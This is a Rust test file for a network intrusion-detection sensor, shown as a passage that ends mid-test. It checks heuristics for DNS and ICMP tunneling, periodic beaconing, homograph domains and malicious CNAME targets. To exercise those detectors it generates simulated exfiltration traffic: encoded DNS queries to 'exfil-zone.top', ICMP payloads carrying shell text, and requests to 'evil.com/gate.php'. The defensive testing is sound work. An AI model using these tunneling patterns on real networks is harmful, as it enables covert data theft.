fn chunk(i: u64, len: usize) -> String {
    let mut out = String::with_capacity(len);
    let mut state = i.wrapping_mul(6364136223846793005).wrapping_add(1);
    for _ in 0..len {
        state = state.wrapping_mul(6364136223846793005).wrapping_add(1442695040888963407);
        out.push(char::from(b'a' + ((state >> 33) % 26) as u8));
    }
    out
}

#[test]
fn a_sustained_encoded_channel_is_reported_once() {
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    for i in 0..300u64 {
        tunnel_query(&mut h, "10.0.0.5", &format!("{}.t.exfil-zone.top", chunk(i, 40)), i * 2);
    }
    let tunnels: Vec<_> = h.events().into_iter().filter(|e| e.info.contains("dns tunneling")).collect();
    assert_eq!(tunnels.len(), 1, "one report per (source, zone) per window, not one per packet");
}

#[test]
fn the_same_volume_delivered_as_a_burst_is_not_reported() {
    // a workstation opening a folder full of files hammers its reputation service like this
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    for i in 0..300u64 {
        tunnel_query(&mut h, "10.0.0.5", &format!("{}.t.exfil-zone.top", chunk(i, 40)), 10);
    }
    assert!(h.events().iter().all(|e| !e.info.contains("dns tunneling")), "a burst is not a session");
}

#[test]
fn a_reputation_service_is_never_reported_however_much_it_is_used() {
    // sxl.sophos.com is NOT in data/whitelist.txt - HASH_LABEL_SERVICE_ZONES is what covers it
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    for i in 0..600u64 {
        tunnel_query(&mut h, "10.0.0.6", &format!("{}.sxl.sophos.com", chunk(i, 40)), i * 2);
    }
    let noisy: Vec<_> = h.events().into_iter().filter(|e| e.info.contains("suspicious")).collect();
    assert!(noisy.is_empty(), "an antivirus lookup must produce nothing at all: {noisy:?}");
}

#[test]
fn a_blocklist_is_never_reported() {
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    for i in 0..900u64 {
        let name = format!("{}.{}.{}.{}.zen.spamhaus.org", i % 254 + 1, i % 251 + 1, i % 247 + 1, i % 241 + 1);
        tunnel_query(&mut h, "10.0.0.7", &name, i * 2);
    }
    assert!(h.events().iter().all(|e| !e.info.contains("dns tunneling")));
}

#[test]
fn use_heuristics_false_silences_it() {
    // heuristic_enabled() only consults DISABLED_HEURISTICS, so this needs the use_heuristics
    // check too - without it an operator who turned heuristics off still got these events.
    let mut h = Harness::with_options(&[], HarnessOptions::quiet());
    for i in 0..300u64 {
        tunnel_query(&mut h, "10.0.0.5", &format!("{}.t.exfil-zone.top", chunk(i, 40)), i * 2);
    }
    assert!(h.events().iter().all(|e| !e.info.contains("dns tunneling")));
}

#[test]
fn muting_it_silences_it() {
    let mut h = Harness::with_options(
        &[],
        HarnessOptions { extra: vec!["DISABLED_HEURISTICS dns_tunneling".to_string()], ..HarnessOptions::heuristics() },
    );
    for i in 0..300u64 {
        tunnel_query(&mut h, "10.0.0.5", &format!("{}.t.exfil-zone.top", chunk(i, 40)), i * 2);
    }
    assert!(h.events().iter().all(|e| !e.info.contains("dns tunneling")));
}

// --- longest-match precedence: specific trail vs whitelisted ancestor ---
//
// Suppressing a name whenever ANY ancestor domain is whitelisted makes every exact trail on a
// shared platform (`*.googleusercontent.com`, ...) dead on arrival - 3,082 real static trails.
// An exact, more-specific trail therefore fires; a whitelisted ancestor still suppresses
// heuristics and wildcard trails (see sensor/docs/BEHAVIOUR.md).

fn harness_with_user_whitelist(trails: &[(&str, &str, &str)], entries: &[&str]) -> (Harness, std::path::PathBuf) {
    let path = std::env::temp_dir().join(format!(
        "mt-user-whitelist-{}-{:x}",
        std::process::id(),
        std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_nanos()
    ));
    std::fs::write(&path, format!("{}\n", entries.join("\n"))).expect("write user whitelist");
    let h = Harness::with_options(
        trails,
        HarnessOptions { extra: vec![format!("USER_WHITELIST {}", path.display())], ..HarnessOptions::quiet() },
    );
    (h, path)
}

#[test]
fn trail_under_whitelisted_parent_fires() {
    let (mut h, wl) =
        harness_with_user_whitelist(&[("bad.platform.invalid", MALWARE.0, MALWARE.1)], &["platform.invalid"]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("bad.platform.invalid"))), 1);
    assert_eq!(h.trails(), vec!["bad.platform.invalid"]);
    let _ = std::fs::remove_file(wl);
}

#[test]
fn subdomain_of_trail_under_whitelisted_parent_fires() {
    let (mut h, wl) =
        harness_with_user_whitelist(&[("bad.platform.invalid", MALWARE.0, MALWARE.1)], &["platform.invalid"]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40001, 53, &dns("www.bad.platform.invalid"))), 1);
    assert_eq!(h.trails(), vec!["(www).bad.platform.invalid"]);
    let _ = std::fs::remove_file(wl);
}

#[test]
fn whitelisted_sibling_without_trail_stays_silent() {
    let (mut h, wl) =
        harness_with_user_whitelist(&[("bad.platform.invalid", MALWARE.0, MALWARE.1)], &["platform.invalid"]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40002, 53, &dns("benign.platform.invalid"))), 1);
    // the sibling matches no trail, and the whitelisted parent still keeps the heuristics off
    assert!(h.events().is_empty());
    let _ = std::fs::remove_file(wl);
}

#[test]
fn whitelist_entry_equal_to_trail_still_wins() {
    // a tie goes to the whitelist: the operator explicitly cleared this exact name
    let (mut h, wl) = harness_with_user_whitelist(
        &[("cleared.platform.invalid", MALWARE.0, MALWARE.1)],
        &["cleared.platform.invalid"],
    );
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40003, 53, &dns("cleared.platform.invalid"))), 1);
    assert!(h.events().is_empty());
    let _ = std::fs::remove_file(wl);
}

#[test]
fn wildcard_trail_still_suppressed_by_whitelisted_ancestor() {
    // only EXACT-name trail hits earn the precedence; the wildcard regexset does not
    let (mut h, wl) =
        harness_with_user_whitelist(&[(r"dga[0-9]+\.platform\.test", MALWARE.0, MALWARE.1)], &["platform.invalid"]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40004, 53, &dns("dga1234.platform.invalid"))), 1);
    assert!(h.events().is_empty());
    let _ = std::fs::remove_file(wl);
}

#[test]
fn http_trail_on_whitelisted_platform_host_fires() {
    let (mut h, wl) =
        harness_with_user_whitelist(&[("cdn.platform.invalid/mal.php", MALWARE.0, MALWARE.1)], &["platform.invalid"]);
    h.feed_ip(&http_packet(&http_get("/mal.php", Some("cdn.platform.invalid"), "curl/8"), "203.0.113.9", 50000), 1);
    let events = h.events();
    assert_eq!(events.len(), 1, "{events:?}");
    assert!(events[0].trail.contains("cdn.platform.invalid"), "{events:?}");
    let _ = std::fs::remove_file(wl);
}

#[test]
fn http_heuristic_under_whitelisted_ancestor_stays_silent() {
    // precedence never re-enables HEURISTICS on a whitelisted platform: benign software
    // downloads from CDN hosts must not turn into "direct .exe download" noise
    let wl = std::env::temp_dir().join(format!("mt-user-whitelist-{}-heur", std::process::id()));
    std::fs::write(&wl, "platform.invalid\n").expect("write user whitelist");
    let mut h = Harness::with_options(
        &[],
        HarnessOptions {
            use_heuristics: true,
            extra: vec![format!("USER_WHITELIST {}", wl.display())],
            ..HarnessOptions::quiet()
        },
    );
    h.feed_ip(
        &http_packet(&http_get("/setup.exe", Some("storage.platform.invalid"), "curl/8"), "203.0.113.9", 50001),
        1,
    );
    assert!(h.events().is_empty(), "{:?}", h.events());
    let _ = std::fs::remove_file(wl);
}

// --- periodic-beaconing heuristic ---------------------------------------------------

#[test]
fn a_timer_like_connection_pattern_fires_beaconing_once() {
    let mut h = Harness::with_options(&[], HarnessOptions { use_heuristics: true, ..HarnessOptions::quiet() });
    // nine SYNs to one destination, exactly 30 s apart: the eighth gap completes the verdict
    for i in 0..12u64 {
        h.feed_ip(&ipv4(6, "10.0.0.5", "93.184.216.34", &tcp(50000, 443, 0x02, b"")), 1000 + 30 * i);
    }
    let events = h.events();
    assert_eq!(events.len(), 1, "one beacon event, not one per packet {events:?}");
    assert!(events[0].trail.contains("93.184.216.34:443"), "{events:?}");
    assert_eq!(events[0].info, "potential periodic beaconing (suspicious)");
}

#[test]
fn a_whitelisted_destination_stays_silent() {
    // the tuning knob for pollers: whitelist the NTP pool / monitoring endpoint, not the victim
    let path = std::env::temp_dir().join(format!(
        "mt-beacon-whitelist-{}-{:x}",
        std::process::id(),
        std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_nanos()
    ));
    std::fs::write(&path, "93.184.216.34\n").expect("write user whitelist");
    let mut h = Harness::with_options(
        &[],
        HarnessOptions {
            use_heuristics: true,
            extra: vec![format!("USER_WHITELIST {}", path.display())],
            ..HarnessOptions::quiet()
        },
    );
    for i in 0..12u64 {
        h.feed_ip(&ipv4(6, "10.0.0.5", "93.184.216.34", &tcp(50000, 443, 0x02, b"")), 1000 + 30 * i);
    }
    assert!(h.events().is_empty(), "{:?}", h.events());
    let _ = std::fs::remove_file(&path);
}

#[test]
fn jittered_and_local_traffic_stay_silent() {
    let mut h = Harness::with_options(&[], HarnessOptions { use_heuristics: true, ..HarnessOptions::quiet() });
    // human-ish jitter around a minute never crosses the CV bound
    let gaps = [52u64, 71, 44, 83, 39, 66, 91, 48, 77, 55];
    let mut sec = 1u64;
    for g in gaps {
        sec += g;
        h.feed_ip(&ipv4(6, "10.0.0.5", "93.184.216.34", &tcp(50000, 443, 0x02, b"")), sec);
    }
    assert!(h.events().is_empty(), "{:?}", h.events());

    // localhost destinations are excluded entirely
    for i in 0..12u64 {
        h.feed_ip(&ipv4(6, "10.0.0.5", "127.0.0.1", &tcp(50001, 8080, 0x02, b"")), 2000 + 30 * i);
    }
    assert!(h.events().is_empty(), "{:?}", h.events());
}

/// An internet client connecting to a server in private address space on a schedule - an uptime
/// monitor, a crawler, an app polling its backend - is a visitor, not the server beaconing. On a
/// live network with a web server exposed this was 51 of 54 beaconing events.
#[test]
fn a_periodic_client_connecting_in_is_not_a_beacon() {
    let mut h = Harness::with_options(&[], HarnessOptions { use_heuristics: true, ..HarnessOptions::quiet() });
    for i in 0..12u64 {
        h.feed_ip(&ipv4(6, "91.54.121.209", "192.168.0.200", &tcp(50000, 443, 0x02, b"")), 1000 + 30 * i);
    }
    assert!(h.events().is_empty(), "inbound visits are not beaconing: {:?}", h.events());
    // nor is one LAN host polling another (a Chromecast on 8008)
    for i in 0..12u64 {
        h.feed_ip(&ipv4(6, "192.168.0.7", "192.168.0.117", &tcp(50002, 8008, 0x02, b"")), 1000 + 30 * i);
    }
    assert!(h.events().is_empty(), "LAN to LAN is not beaconing: {:?}", h.events());

    // the control: the same schedule from the local host outwards still is
    for i in 0..12u64 {
        h.feed_ip(&ipv4(6, "192.168.0.200", "91.54.121.209", &tcp(50001, 443, 0x02, b"")), 2000 + 30 * i);
    }
    assert_eq!(h.events().len(), 1, "{:?}", h.events());
}

/// A BitTorrent client retries every peer in its swarm on a timer: on a live network that was 28
/// beaconing events from one host in 3 hours, one per peer.
#[test]
fn a_swarm_client_retrying_its_peers_is_not_a_beacon() {
    let mut h = Harness::with_options(&[], HarnessOptions { use_heuristics: true, ..HarnessOptions::quiet() });
    for i in 0..12u64 {
        for peer in 1..=20u8 {
            let dst = format!("91.54.121.{peer}");
            h.feed_ip(
                &ipv4(6, "192.168.0.240", &dst, &tcp(51413, 50000 + peer as u16, 0x02, b"")),
                1000 + 60 * i + peer as u64,
            );
        }
    }
    assert!(h.events().is_empty(), "one timer per swarm peer is not beaconing: {:?}", h.events());

    // the control: another host keeping the same timer to ONE address still is a beacon
    for i in 0..12u64 {
        h.feed_ip(&ipv4(6, "192.168.0.241", "91.54.121.1", &tcp(50001, 50001, 0x02, b"")), 1000 + 60 * i);
    }
    assert_eq!(h.events().len(), 1, "{:?}", h.events());
}

/// #19667: a beacon to an address the client resolved, or reached with an SNI, names it - one
/// manual lookup less per event. Another client's lookup does not name its beacon.
#[test]
fn a_beacon_is_named_by_what_its_client_resolved() {
    let beacon_trail = |first: &[Vec<u8>], src: &str, dst: &str| {
        let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
        for packet in first {
            h.feed_ip(packet, 999);
        }
        for i in 0..12u64 {
            h.feed_ip(&ipv4(6, src, dst, &tcp(50000, 443, 0x02, b"")), 1000 + 30 * i);
        }
        let events = h.events();
        assert_eq!(events.len(), 1, "{events:?}");
        // the name never reaches the info, where severity is read by regex
        assert_eq!(events[0].info, "potential periodic beaconing (suspicious)");
        events[0].trail.clone()
    };
    let answer = from_resolver(&cname_response(1, "cdn40.giants-software.com", &["edge.example-cdn.net"]));
    assert_eq!(
        beacon_trail(std::slice::from_ref(&answer), "10.0.0.5", "93.184.216.34"),
        "93.184.216.34:443 (cdn40.giants-software.com)"
    );
    assert_eq!(beacon_trail(&[answer], "10.0.0.6", "93.184.216.34"), "93.184.216.34:443");

    let hello = maltrail_sensor::protocols::tls::build_client_hello("update.example.org", true);
    let hello = ipv4(6, "10.0.0.5", "198.51.100.7", &tcp(50400, 443, 0x18, &hello));
    assert_eq!(beacon_trail(&[hello], "10.0.0.5", "198.51.100.7"), "198.51.100.7:443 (update.example.org)");
}

#[test]
fn beaconing_off_with_heuristics_disabled() {
    // quiet() = USE_HEURISTICS false: the default harness posture must produce nothing
    let mut h = Harness::new(&[]);
    for i in 0..12u64 {
        h.feed_ip(&ipv4(6, "10.0.0.5", "93.184.216.35", &tcp(50000, 443, 0x02, b"")), 1000 + 30 * i);
    }
    assert!(h.events().is_empty(), "{:?}", h.events());
}

#[test]
fn a_muted_udp_or_web_scan_heuristic_tracks_nothing() {
    // DISABLED_HEURISTICS used to mute only the alert: every UDP packet and HTTP request was still
    // recorded into scan state nobody would read.
    for muted in [false, true] {
        let mut options = HarnessOptions::heuristics();
        if muted {
            options.extra.push("DISABLED_HEURISTICS udp_scanning, web_scanning".to_string());
        }
        let mut h = Harness::with_options(&[], options);
        for i in 0..20u16 {
            let packet =
                eth(&ipv4(17, "203.0.113.9", "198.51.100.7", &udp(40000 + i, 1000 + i, &[0u8; 8])), 0x0800, None);
            h.feed(&packet, i as u64, 0, 14);
            let request = http_get(&format!("/dir{i}/index.html"), Some("198.51.100.8"), "curl/8.0");
            let packet =
                eth(&ipv4(6, "203.0.113.9", "198.51.100.8", &tcp(41000 + i, 80, 0x18, &request)), 0x0800, None);
            h.feed(&packet, i as u64, 0, 14);
        }
        let keys = h.state.scan.key_count();
        let tick = eth(&ipv4(17, "203.0.113.9", "192.0.2.2", &udp(1, 2, &[0u8; 8])), 0x0800, None);
        h.feed(&tick, 25, 0, 14);
        let scans = h.events().into_iter().filter(|e| e.info.contains("potential udp scanning")).count();
        if muted {
            assert_eq!(keys, 0, "a muted heuristic still built scan state");
            assert_eq!(scans, 0);
        } else {
            assert_eq!(keys, 2, "one UDP and one web bucket expected");
            assert_eq!(scans, 1, "positive control: the same traffic must alert when not muted");
        }
    }
}

fn echo_request(src: &str, dst: &str, seq: u16, payload: &[u8]) -> Vec<u8> {
    let mut icmp = vec![8, 0, 0, 0, 0x12, 0x34];
    icmp.extend_from_slice(&seq.to_be_bytes());
    icmp.extend_from_slice(payload);
    eth(&ipv4(1, src, dst, &icmp), 0x0800, None)
}

fn icmp_tunnel_events(payload: impl Fn(u16) -> Vec<u8>) -> usize {
    icmp_tunnel_events_to("198.51.100.77", payload)
}

fn icmp_tunnel_events_to(dst: &str, payload: impl Fn(u16) -> Vec<u8>) -> usize {
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    for seq in 0..40u16 {
        h.feed(&echo_request("10.0.0.5", dst, seq, &payload(seq)), 1 + u64::from(seq) / 4, 0, 14);
    }
    h.feed(&echo_request("10.0.0.6", "192.0.2.1", 0, &[]), 20, 0, 14);
    h.events().into_iter().filter(|e| e.info.contains("icmp tunneling")).count()
}

#[test]
fn icmp_tunnel_is_detected_and_real_pings_are_not() {
    // icmpsh/ptunnel-like: data in every request
    let tunnel = icmp_tunnel_events(|seq| format!("C:\\> dir /s part {seq} {}", u32::from(seq) * 7919).into_bytes());
    assert_eq!(tunnel, 1, "a tunnel must be reported, once");
    // the same payloads to the local router: a Mac does this, a tunnel's far end is never here
    let to_router = icmp_tunnel_events_to("192.168.0.1", |seq| format!("C:\\> dir /s part {seq}").into_bytes());
    assert_eq!(to_router, 0, "echo to a private address reported as a tunnel");

    let windows = |_| b"abcdefghijklmnopqrstuvwabcdefghi".to_vec();
    let linux = |seq: u16| {
        let mut p = vec![0u8; 16];
        p[..2].copy_from_slice(&seq.to_be_bytes()); // the timestamp changes every packet
        p.extend(16u8..56);
        p
    };
    let macos = |seq: u16| {
        let mut p = vec![0u8; 8];
        p[..2].copy_from_slice(&seq.to_be_bytes());
        p.extend(8u8..56);
        p
    };
    let zeros = |_| vec![0u8; 64];
    let monitor = |_| b"Prometheus Blackbox Exporter".to_vec();
    // `ping -p 1234`: a changing timestamp, then a fill no table knows
    let custom_fill = |seq: u16| {
        let mut p = vec![0u8; 16];
        p[..2].copy_from_slice(&seq.to_be_bytes());
        p.extend([0x12, 0x34].repeat(20));
        p
    };
    for (name, events) in [
        ("windows", icmp_tunnel_events(windows)),
        ("linux", icmp_tunnel_events(linux)),
        ("macos", icmp_tunnel_events(macos)),
        ("zeros", icmp_tunnel_events(zeros)),
        ("constant monitoring payload", icmp_tunnel_events(monitor)),
        ("custom fill after a timestamp", icmp_tunnel_events(custom_fill)),
    ] {
        assert_eq!(events, 0, "{name} ping reported as a tunnel");
    }
}

#[test]
fn idn_homograph_of_a_whitelisted_domain_is_detected() {
    // The harness whitelist is empty unless USER_WHITELIST is set; an empty user file loads the
    // shipped data/whitelist.txt with it, which is the reference set this heuristic needs.
    let empty = std::env::temp_dir().join(format!("mt-homograph-{}.txt", std::process::id()));
    std::fs::write(&empty, "").unwrap();
    let query = |name: &str| {
        let mut options = HarnessOptions::heuristics();
        options.extra.push(format!("USER_WHITELIST {}", empty.display()));
        let mut h = Harness::with_options(&[], options);
        h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns(name))), 1);
        h.events().into_iter().filter(|e| e.info.contains("homograph")).map(|e| e.info).collect::<Vec<_>>()
    };
    // Cyrillic а + "pple.com", and all-Cyrillic "аррӏе.com"
    assert_eq!(query("xn--pple-43d.com"), vec!["potential homograph of apple.com (suspicious)"]);
    assert_eq!(query("xn--80ak6aa92e.com"), vec!["potential homograph of apple.com (suspicious)"]);
    // an ordinary IDN and the real name stay silent
    assert!(query("xn--mnchen-3ya.de").is_empty());
    assert!(query("apple.com").is_empty());
    let _ = std::fs::remove_file(&empty);
}

// --- CNAME targets in DNS responses ---------------------------------------------

/// A response to `query` (A, IN) whose answer is a CNAME chain to each of `targets` in turn,
/// then an A record. The first answer's owner is a compression pointer to the question, the
/// later ones point at the previous target's RDATA - the shape resolvers send.
fn cname_response(id: u16, query: &str, targets: &[&str]) -> Vec<u8> {
    let mut out = Vec::new();
    out.extend_from_slice(&id.to_be_bytes());
    out.extend_from_slice(&0x8180u16.to_be_bytes()); // response, RD, RA, NOERROR
    out.extend_from_slice(&1u16.to_be_bytes());
    out.extend_from_slice(&(targets.len() as u16 + 1).to_be_bytes());
    out.extend_from_slice(&[0, 0, 0, 0]);
    let mut owner = out.len() as u16; // the question name starts here
    for label in query.split('.') {
        out.push(label.len() as u8);
        out.extend_from_slice(label.as_bytes());
    }
    out.extend_from_slice(&[0, 0, 1, 0, 1]);
    for target in targets {
        out.extend_from_slice(&(0xc000 | owner).to_be_bytes());
        out.extend_from_slice(&[0, 5, 0, 1, 0, 0, 0, 60]);
        let rdata: Vec<u8> = target
            .split('.')
            .flat_map(|l| std::iter::once(l.len() as u8).chain(l.bytes()))
            .chain(std::iter::once(0))
            .collect();
        out.extend_from_slice(&(rdata.len() as u16).to_be_bytes());
        owner = out.len() as u16;
        out.extend_from_slice(&rdata);
    }
    out.extend_from_slice(&(0xc000 | owner).to_be_bytes());
    out.extend_from_slice(&[0, 1, 0, 1, 0, 0, 0, 60, 0, 4, 93, 184, 216, 34]);
    out
}

/// The resolver at 8.8.8.8 answering the client 10.0.0.5:40000.
fn from_resolver(payload: &[u8]) -> Vec<u8> {
    ipv4(17, "8.8.8.8", "10.0.0.5", &udp(53, 40000, payload))
}

#[test]
fn a_listed_cname_target_is_reported_against_the_client_that_asked() {
    let mut h = trails(&[("evil-cname.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&from_resolver(&cname_response(1, "innocent.org", &["cdn.example-edge.net", "x.evil-cname.com"])), 1);
    let events = h.events();
    assert_eq!(events.len(), 1, "{events:?}");
    let e = &events[0];
    // Who did what: the CLIENT looked the name up, so it is the source - exactly as for the
    // query event a direct lookup of the same name would have produced. The resolver only
    // answered; reporting it as the source would accuse the DNS server.
    assert_eq!((e.src_ip.as_str(), e.src_port.as_str()), ("10.0.0.5", "40000"));
    assert_eq!((e.dst_ip.as_str(), e.dst_port.as_str()), ("8.8.8.8", "53"));
    assert_eq!(e.trail_type, "DNS");
    assert_eq!(e.trail, "(x).evil-cname.com (innocent.org)", "the alias the client actually asked for must be shown");
    assert_eq!(e.info, "malware (dummy)");
}

#[test]
fn an_unlisted_chain_reports_nothing() {
    let mut h = trails(&[("evil-cname.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&from_resolver(&cname_response(1, "innocent.org", &["cdn.example-edge.net"])), 1);
    assert!(h.events().is_empty());
}

#[test]
fn a_flood_of_responses_does_not_become_a_flood_of_events() {
    let mut h = trails(&[("evil-cname.com", MALWARE.0, MALWARE.1)]);
    // Many responses for one lookup - retransmissions, a resolver answering repeatedly, a client
    // in a retry loop - and many targets in one response.
    let targets: Vec<String> = (0..50).map(|i| format!("n{i}.evil-cname.com")).collect();
    let targets: Vec<&str> = targets.iter().map(String::as_str).collect();
    for id in 0..500u16 {
        h.feed_ip(&from_resolver(&cname_response(id, "innocent.org", &targets)), 1 + u64::from(id) / 100);
    }
    let events = h.events();
    assert!(!events.is_empty(), "the control: the chain does carry a listed name");
    let distinct: std::collections::BTreeSet<&str> = events.iter().map(|e| e.trail.as_str()).collect();
    assert_eq!(distinct.len(), 1, "one response fanned out into an event per target: {distinct:?}");

    // ...and no more of them than the same client asking for that name directly 500 times.
    let mut direct = trails(&[("evil-cname.com", MALWARE.0, MALWARE.1)]);
    for id in 0..500u16 {
        let mut q = dns("n0.evil-cname.com");
        q[0..2].copy_from_slice(&id.to_be_bytes());
        direct.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &q)), 1 + u64::from(id) / 100);
    }
    assert!(
        events.len() <= direct.events().len(),
        "{} events against {} for direct lookups",
        events.len(),
        direct.events().len()
    );
}

#[test]
fn a_cname_target_is_not_judged_by_the_heuristics() {
    // as a lookup this one would be a homograph of apple.com (an empty USER_WHITELIST loads the
    // shipped data/whitelist.txt, which the homograph check needs)
    let empty = std::env::temp_dir().join(format!("mt-cname-homograph-{}.txt", std::process::id()));
    std::fs::write(&empty, "").unwrap();
    let mut options = HarnessOptions::heuristics();
    options.extra.push(format!("USER_WHITELIST {}", empty.display()));
    let mut h = Harness::with_options(&[], options);
    let target = "xn--pple-43d.com";
    h.feed_ip(&from_resolver(&cname_response(1, "innocent.org", &[target])), 1);
    assert!(h.events().is_empty(), "{:?}", h.events());
    // ...and that check left no "clean" verdict behind: asked for directly, it is still judged.
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40001, 53, &dns(target))), 2);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40002, 53, &dns(target))), 3);
    assert!(h.events().iter().any(|e| e.info.contains("homograph")), "{:?}", h.events());
    let _ = std::fs::remove_file(&empty);
}

/// `cname_response` with the question's QTYPE changed (28 = AAAA).
fn with_qtype(mut response: Vec<u8>, query: &str, qtype: u16) -> Vec<u8> {
    let at = 12 + query.len() + 2; // header, the encoded name (labels + length bytes + root)
    response[at..at + 2].copy_from_slice(&qtype.to_be_bytes());
    response
}

const IPINFO: (&str, &str) = ("ipinfo (suspicious)", "(static)");

#[test]
fn an_alias_listed_like_the_name_asked_for_does_not_split_the_lookup() {
    // checkip.amazonaws.com -> checkip.check-ip.aws.a2z.com, both ipinfo: one lookup, one threat.
    let listed = [("checkip.amazonaws.com", IPINFO.0, IPINFO.1), ("check-ip.aws.a2z.com", IPINFO.0, IPINFO.1)];
    let query = "checkip.amazonaws.com";
    let response = cname_response(1, query, &["checkip.check-ip.aws.a2z.com"]);

    // A: the request reported the lookup; the alias adds nothing.
    let mut h = trails(&listed);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns(query))), 1);
    h.feed_ip(&from_resolver(&response), 1);
    let trails_seen: Vec<String> = h.events().iter().map(|e| e.trail.clone()).collect();
    assert_eq!(
        trails_seen,
        vec![format!("{query} (resolved 93.184.216.34)")],
        "the request's event, and nothing for its echo"
    );

    // AAAA is a checked request like A: its echo adds nothing either.
    let mut h = trails(&listed);
    h.feed_ip(&from_resolver(&with_qtype(response.clone(), query, 28)), 1);
    assert!(h.events().is_empty(), "{:?}", h.events());

    // PTR: the request is never checked, so the response is the only record of the lookup. It
    // stays, under the name that was asked for, so it lands in the same threat.
    let mut h = trails(&listed);
    h.feed_ip(&from_resolver(&with_qtype(response.clone(), query, 12)), 1);
    let events = h.events();
    assert_eq!(events.len(), 1, "a PTR lookup must not vanish: {events:?}");
    assert_eq!((events[0].trail.as_str(), events[0].info.as_str()), (query, IPINFO.0));
    assert_eq!(events[0].src_ip, "10.0.0.5");
}

#[test]
fn an_alias_listed_under_another_label_is_still_reported() {
    // The name asked for is ipinfo, the alias is malware: that is news, and it keeps its own trail.
    let mut h = trails(&[("checkip.amazonaws.com", IPINFO.0, IPINFO.1), ("evil-cname.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&from_resolver(&cname_response(1, "checkip.amazonaws.com", &["x.evil-cname.com"])), 1);
    let events = h.events();
    assert_eq!(events.len(), 1, "{events:?}");
    assert_eq!(events[0].trail, "(x).evil-cname.com (checkip.amazonaws.com)");
    assert_eq!(events[0].info, MALWARE.0);
}

#[test]
fn hostile_answer_sections_never_panic() {
    let mut h = trails(&[("evil-cname.com", MALWARE.0, MALWARE.1)]);
    let good = cname_response(1, "innocent.org", &["x.evil-cname.com"]);
    // Every truncation of a valid response, then a pointer that points at itself.
    for n in 12..good.len() {
        h.feed_ip(&from_resolver(&good[..n]), 1);
    }
    let mut looped = good.clone();
    let at = looped.len() - 16; // inside the last answer's owner pointer
    looped[at] = 0xc0;
    looped[at + 1] = at as u8;
    h.feed_ip(&from_resolver(&looped), 2);
}

// --- header-name case, AAAA questions, DNS over TCP --------------------------------------------

#[test]
fn http_header_names_match_in_any_case() {
    // RFC 9110: field names are case-insensitive, and HTTP/2-era client libraries send `host:` and
    // `user-agent:` over HTTP/1.1 too.
    for (host, ua) in [("host", "user-agent"), ("HOST", "User-agent"), ("Host", "User-Agent")] {
        let request = format!("GET /gate.php HTTP/1.1\r\n{host}: evil.com\r\n{ua}: sqlmap/1.7\r\n\r\n");
        let packet = http_packet(request.as_bytes(), "203.0.113.20", 50000);

        let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
        h.feed_ip(&packet, 1);
        assert_eq!(h.trails(), vec!["evil.com"], "{host}: the Host domain");

        let mut h = trails(&[("evil.com/gate.php", MALWARE.0, "(static)")]);
        h.feed_ip(&packet, 1);
        assert_eq!(h.trails(), vec!["evil.com/gate.php"], "{host}: the URL is built from the Host, not the address");

        let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
        h.feed_ip(&packet, 1);
        let ua_events: Vec<_> = h.events().into_iter().filter(|e| e.trail_type == "UA").collect();
        assert_eq!(ua_events.len(), 1, "{ua}: {ua_events:?}");
    }
    // negative control: the same request for a clean name
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&http_packet(b"GET / HTTP/1.1\r\nhost: clean.example\r\n\r\n", "203.0.113.20", 50000), 1);
    assert!(h.events().is_empty(), "{:?}", h.events());
}

fn resolver_query(sport: u16, name: &str, qtype: u16) -> Vec<u8> {
    ipv4(17, "10.0.0.5", "8.8.8.8", &udp(sport, 53, &dns_query(name, qtype, 1, 0x0100)))
}

#[test]
fn aaaa_only_lookup_is_checked() {
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&resolver_query(40000, "evil.com", 28), 1);
    assert_eq!(h.trails(), vec!["evil.com"]);

    // negative controls: a clean AAAA, and PTR, which still is not a domain lookup
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&resolver_query(40000, "clean.org", 28), 1);
    h.feed_ip(&resolver_query(40001, "evil.com", 12), 1);
    assert!(h.events().is_empty(), "{:?}", h.events());
}

#[test]
fn dual_stack_lookup_is_one_event() {
    // glibc asks A then AAAA from one socket, systemd-resolved from two, Happy Eyeballs clients
    // often AAAA first; each is one lookup.
    for (first, second, second_port) in [(1, 28, 40000), (1, 28, 40001), (28, 1, 40001)] {
        let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
        h.feed_ip(&resolver_query(40000, "evil.com", first), 1);
        h.feed_ip(&resolver_query(41000, "clean.org", 1), 1); // other traffic in between
        h.feed_ip(&resolver_query(second_port, "evil.com", second), 2);
        assert_eq!(h.trails(), vec!["evil.com"], "{first} then {second} from port {second_port}");
    }
    // ...but the next lookup is its own event, as is another host's
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&resolver_query(40000, "evil.com", 1), 1);
    h.feed_ip(&resolver_query(40000, "evil.com", 28), 1);
    h.feed_ip(&resolver_query(40002, "evil.com", 1), 5);
